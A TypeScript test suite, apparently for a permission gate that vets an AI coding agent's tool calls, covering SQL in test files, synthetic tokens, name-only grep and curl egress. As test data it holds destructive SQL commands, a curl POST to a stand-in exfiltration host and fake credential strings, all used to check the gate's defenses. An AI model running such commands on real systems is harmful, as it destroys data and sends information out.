/**
 * beta.19 field false positives (11.11): SQL text in a test file run on an in-memory database, fake test tokens in a written file,
 * a name-only recursive grep, and the reason of the egress ask on a curl POST. Every allow case has a twin that must still ask.
 * Nothing here touches ~/.opengate or Telegram. Token-shaped fixtures are assembled at run time so this file is itself
 * writable under the gate.
 */
import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { DEFAULT_POLICY, withBuiltins, decide, type Policy } from "./policy.ts";
import { runGate } from "./gate.ts";
import { Ledger } from "./ledger.ts";
import { rmTree } from "./fs.testkit.ts";
import { syntheticCredentialsOnly } from "./redact.ts";

type Verdict = { action: string; reason: string };
type Call = { tool?: string; input?: unknown; cmd?: string };

/** Judge calls in one fresh directory/ledger. `files` are written through the Write tool first (taint table); `plain` files are not. */
async function judge(calls: Call[], files: Record<string, string> = {}, plain: Record<string, string> = {}, policy: Policy = DEFAULT_POLICY): Promise<Verdict[]> {
  const root = mkdtempSync(join(tmpdir(), "og-b19-"));
  const ledger = new Ledger(join(root, "ledger.db"));
  try {
    const raw = (tool: string, input: unknown) => JSON.stringify({ session_id: "b19", hook_event_name: "PreToolUse", cwd: root, tool_name: tool, tool_input: input });
    const deps = { policy, ledger, env: { OPENGATE_AGENT: "claude-code" } };
    for (const [name, text] of Object.entries(plain)) { const p = join(root, name); mkdirSync(dirname(p), { recursive: true }); writeFileSync(p, text); }
    for (const [name, text] of Object.entries(files)) {
      const p = join(root, name);
      mkdirSync(dirname(p), { recursive: true });
      writeFileSync(p, text);
      await runGate(raw("Write", { file_path: p, content: text }), deps);
    }
    const out: Verdict[] = [];
    for (const c of calls) {
      const input = c.tool ? (c.input as Record<string, unknown>) : { command: (c.cmd ?? "").replaceAll("@ROOT@", root) };
      const fixed = c.tool && typeof input.file_path === "string" && !String(input.file_path).startsWith("/") ? { ...input, file_path: join(root, input.file_path) } : input;
      const h = JSON.parse((await runGate(raw(c.tool ?? "Bash", fixed), deps)).stdout).hookSpecificOutput as { permissionDecision: string; permissionDecisionReason?: string };
      out.push({ action: h.permissionDecision, reason: h.permissionDecisionReason ?? "" });
    }
    return out;
  } finally { ledger.close(); rmTree(root); }
}

// ── 1. SQL text inside a test file ───────────────────────────────────────────

const SQL_BODY = [
  "$db->exec('UPDATE reservations SET stripe_session_id = NULL');",
  "$db->exec('DELETE FROM reservations');",
  "$db->exec('DROP TABLE IF EXISTS reservations');",
  "$db->exec('TRUNCATE TABLE audit');",
].join("\n");
const PHP_MEMORY = `<?php\n$db = new PDO('sqlite::memory:');\n${SQL_BODY}\n`;
const PHP_SERVER = `<?php\n$db = new PDO('mysql:host=db1;dbname=prod', 'u', getenv('P'));\n${SQL_BODY}\n`;
const PHP_NO_DB = `<?php\n${SQL_BODY}\n`;
const PY_MEMORY = "import sqlite3\nconn = sqlite3.connect(':memory:')\nconn.execute(\"UPDATE t SET a = 1\")\nconn.execute(\"DELETE FROM t\")\nconn.execute(\"DROP TABLE t\")\n";
const PY_SERVER = "import sqlite3, psycopg2\nconn = sqlite3.connect(':memory:')\nreal = psycopg2.connect('dbname=prod')\nreal.cursor().execute(\"DROP TABLE t\")\nconn.execute(\"DELETE FROM t\")\n";
const JS_MEMORY = "import { DatabaseSync } from 'node:sqlite';\nconst db = new DatabaseSync(':memory:');\ndb.exec('DELETE FROM t');\ndb.exec('DROP TABLE t');\n";

test("a test file whose SQL fixtures run on an in-memory database is not a destructive statement", async () => {
  const v = await judge(
    [{ cmd: "php ops/tests/stripe_overlap_364_test.php" }, { cmd: "python3 tests/test_db.py" }, { cmd: "node tests/db.test.mjs" }, { cmd: "php ops/tests/stripe_overlap_364_test.php --verbose" }],
    { "ops/tests/stripe_overlap_364_test.php": PHP_MEMORY, "tests/test_db.py": PY_MEMORY, "tests/db.test.mjs": JS_MEMORY },
  );
  for (const x of v) assert.equal(x.action, "allow", x.reason);
});

test("the same SQL still asks when the file is not provably on a throw-away database", async () => {
  // a test-looking path is never the reason to allow: no in-memory marker, or a server one next to it
  const v = await judge(
    [{ cmd: "php ops/tests/no_db_test.php" }, { cmd: "php ops/tests/prod_test.php" }, { cmd: "python3 tests/test_prod.py" }, { cmd: "php tools/migrate.php" }],
    { "ops/tests/no_db_test.php": PHP_NO_DB, "ops/tests/prod_test.php": PHP_SERVER, "tests/test_prod.py": PY_SERVER, "tools/migrate.php": PHP_NO_DB },
  );
  for (const x of v) assert.notEqual(x.action, "allow", x.reason);
  assert.match(v[0]!.reason, /WHERE|Drops|truncates/i);
});

test("SQL that is actually sent to a database client or typed inline still asks", async () => {
  const v = await judge([
    { cmd: "mysql -e 'DROP TABLE reservations'" },
    { cmd: "sqlite3 app.db 'DELETE FROM reservations'" },
    { cmd: "psql -c 'UPDATE users SET admin = true'" },
    { cmd: "php -r '$p = new PDO(\"sqlite::memory:\"); $p->exec(\"DROP TABLE x\");'" },
    { cmd: "python3 -c \"import sqlite3; sqlite3.connect(':memory:').execute('DELETE FROM t')\"" },
    { cmd: "mysql <<'SQL'\nTRUNCATE TABLE reservations;\nSQL" },
    { cmd: "ssh db1 \"mysql -e 'DROP TABLE reservations'\"" },
  ]);
  for (const x of v) assert.notEqual(x.action, "allow", x.reason);
});

// ── 2. fake credentials in a written file ────────────────────────────────────

const FAKE = {
  google: ["ya29", "FAKE_ACCESS_TOKEN"].join("."),
  stripe: ["sk", "test", "FAKE"].join("_"),
  stripeLong: ["sk", "test", "FAKE", "FAKE", "FAKE"].join("_"),
  bearer: ["Bearer", ["TEST", "VALUE", "0001"].join("-")].join(" "),
  gh: ["ghp", "x".repeat(24)].join("_"),
};
const TEST_FILE = [
  `ACCESS = "${FAKE.google}"`,
  `access_token = "${FAKE.google}"`,
  `api_key = "${FAKE.stripe}"`,
  `secret_key = "${FAKE.stripeLong}"`,
  `HEADERS = {"Authorization": "${FAKE.bearer}"}`,
  `refresh_token = "${["FAKE", "REFRESH", "1"].join("_")}"`,
].join("\n");

test("write_file of a test file with obviously synthetic tokens is not held", async () => {
  const v = await judge([
    { tool: "Write", input: { file_path: "clipper/tests/test_auth.py", content: TEST_FILE } },
    { tool: "Write", input: { file_path: "clipper/auth_fixture.py", content: TEST_FILE } }, // the marker, not the path, is the reason
    { tool: "Edit", input: { file_path: "clipper/tests/test_auth.py", old_string: "x", new_string: `token = "${FAKE.google}"` } },
  ]);
  for (const x of v) assert.equal(x.action, "allow", x.reason);
});

test("a real-looking credential is still denied, also next to synthetic ones and inside a test path", async () => {
  const real = ["sk", "live", "9fQ2xLmN8pRtVw3YzA6bC1dE"].join("_");
  const v = await judge([
    { tool: "Write", input: { file_path: "src/config.py", content: `KEY = "${real}"\n` } },
    { tool: "Write", input: { file_path: "tests/test_x.py", content: `${TEST_FILE}\nKEY = "${real}"\n` } },
    { tool: "Write", input: { file_path: "tests/test_y.py", content: `token = "${["ghp", "R7kQ2xLmN8pRtVw3YzA6bC1dE9fGh4JkLm5N"].join("_")}"\n` } },
    { tool: "Write", input: { file_path: "tests/test_z.py", content: `token = "${["FAKE", "9fQ2xLmN8pRtVw3YzA6bC1dE"].join("")}"\n` } }, // a marker with a random tail is not synthetic
    { tool: "Write", input: { file_path: "tests/test_w.py", content: `Authorization: ${["Bearer", "TEST-9fQ2xLmN8pRtVw3YzA6bC1dE"].join(" ")}\n` } },
  ]);
  v.forEach((x, i) => assert.equal(x.action, "deny", `#${i} ${x.reason}`));
});

test("syntheticCredentialsOnly: markers on the value, never on the name or prefix", () => {
  assert.equal(syntheticCredentialsOnly(TEST_FILE), true);
  assert.equal(syntheticCredentialsOnly(`password = "${["hunter", "2"].join("")}"`), false); // a toy password is still a password
  assert.equal(syntheticCredentialsOnly(`test_token = "${["Zk3", "9QpLmN8rTvW2YzA6"].join("")}"`), false);
  assert.equal(syntheticCredentialsOnly(`${FAKE.stripe} ${["sk", "live", "9fQ2xLmN8pRtVw3YzA6bC1dE"].join("_")}`), false);
  assert.equal(syntheticCredentialsOnly(`-----BEGIN ${"RSA PRIVATE"} KEY-----\n${"A".repeat(60)}\n`), false);
});

test("the synthetic-value check stays linear on large inputs", () => {
  const line = `api_key = "${["FAKE", "TOKEN", "1"].join("_")}"\n`;
  const t0 = Date.now();
  assert.equal(syntheticCredentialsOnly(line.repeat(60000)), true);
  assert.equal(syntheticCredentialsOnly(`token = "${"FAKE_".repeat(200000)}"`), false); // more than 40 words: not provably synthetic
  assert.equal(syntheticCredentialsOnly(("Bearer " + "TEST-".repeat(10) + "\n").repeat(30000)), true);
  assert.ok(Date.now() - t0 < 20000, `took ${Date.now() - t0} ms`);
});

// ── 3. recursive grep that prints only file names ────────────────────────────

const TREE = { "proj/.ssh/id_ed25519": ["-----BEGIN OPENSSH", "PRIVATE KEY-----"].join(" ") + "\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmU=\n", "proj/src/a.php": "<?php\n" };

test("a recursive grep that lists only file names is not a read of the .env it walks past", async () => {
  const v = await judge(
    [{ cmd: "grep -rln 'needle' @ROOT@/proj" }, { cmd: "grep -rl 'needle' @ROOT@/proj" }, { cmd: "grep -r -l 'needle' @ROOT@/proj" }, { cmd: "grep --recursive --files-with-matches 'needle' @ROOT@/proj" }, { cmd: "grep -rLn 'needle' @ROOT@/proj" }, { cmd: "rg -l --hidden 'needle' @ROOT@/proj" }],
    {}, TREE,
  );
  for (const x of v) assert.equal(x.action, "allow", x.reason);
});

test("any recursive search that can print content, counts or lines still asks", async () => {
  const v = await judge(
    [
    { cmd: "grep -rn 'needle' @ROOT@/proj" }, { cmd: "grep -rno 'a.*' @ROOT@/proj" }, { cmd: "grep -rA2 'needle' @ROOT@/proj" }, { cmd: "grep -rc 'needle' @ROOT@/proj" }, { cmd: "grep -rel 'needle' @ROOT@/proj" },
      { cmd: "grep -r -e 'needle' -m1 -A2 @ROOT@/proj" }, { cmd: "rg --hidden -n 'needle' @ROOT@/proj" }, { cmd: "rg -L --hidden 'needle' @ROOT@/proj" }, { cmd: "grep -rl 'needle' @ROOT@/proj ; grep -rn 'needle' @ROOT@/proj" },
    ],
    {}, TREE,
  );
  v.forEach((x, i) => assert.notEqual(x.action, "allow", `#${i} ${x.reason}`));
});

// ── 4. the reason of the egress ask on a curl with data ──────────────────────

test("curl GET and POST to an allowlisted host are alike; a host-like token in the data is named for what it is", async () => {
  const policy = withBuiltins({ version: 1, default: "allow", rules: [], allowHosts: ["shopa.example.com", "www.shopa.example.com"] } as unknown as Policy);
  const get = "curl -s -o /dev/null -w '%{http_code}' https://www.shopa.example.com/api/health";
  const post = "curl -s -o /dev/null -w '%{http_code}' -X POST -H 'Content-Type: application/json' -d '{\"ok\":true}' https://www.shopa.example.com/api/hook";
  const postHost = "curl -s -o /dev/null -X POST -H 'Content-Type: application/json' -d '{\"callback\":\"https://evil.example.org/x\"}' https://www.shopa.example.com/api/hook";
  const toEvil = "curl -s -X POST -d '{\"a\":1}' https://evil.example.org/collect";
  const v = await judge([{ cmd: get }, { cmd: post }, { cmd: postHost }, { cmd: toEvil }], {}, {}, policy);
  assert.equal(v[0]!.action, "allow", v[0]!.reason);
  assert.equal(v[1]!.action, "allow", v[1]!.reason);
  // (no approver is wired in the test: an ask is reported as a refusal that carries the same reason)
  assert.notEqual(v[2]!.action, "allow", v[2]!.reason);
  assert.notEqual(v[3]!.action, "allow", v[3]!.reason);
  for (const x of [v[2]!, v[3]!]) assert.match(x.reason, /host-like token not on the allowlist \(URL, data or headers\)/);
  assert.equal(decide(policy, "Bash", { command: get }).action, "allow");
});
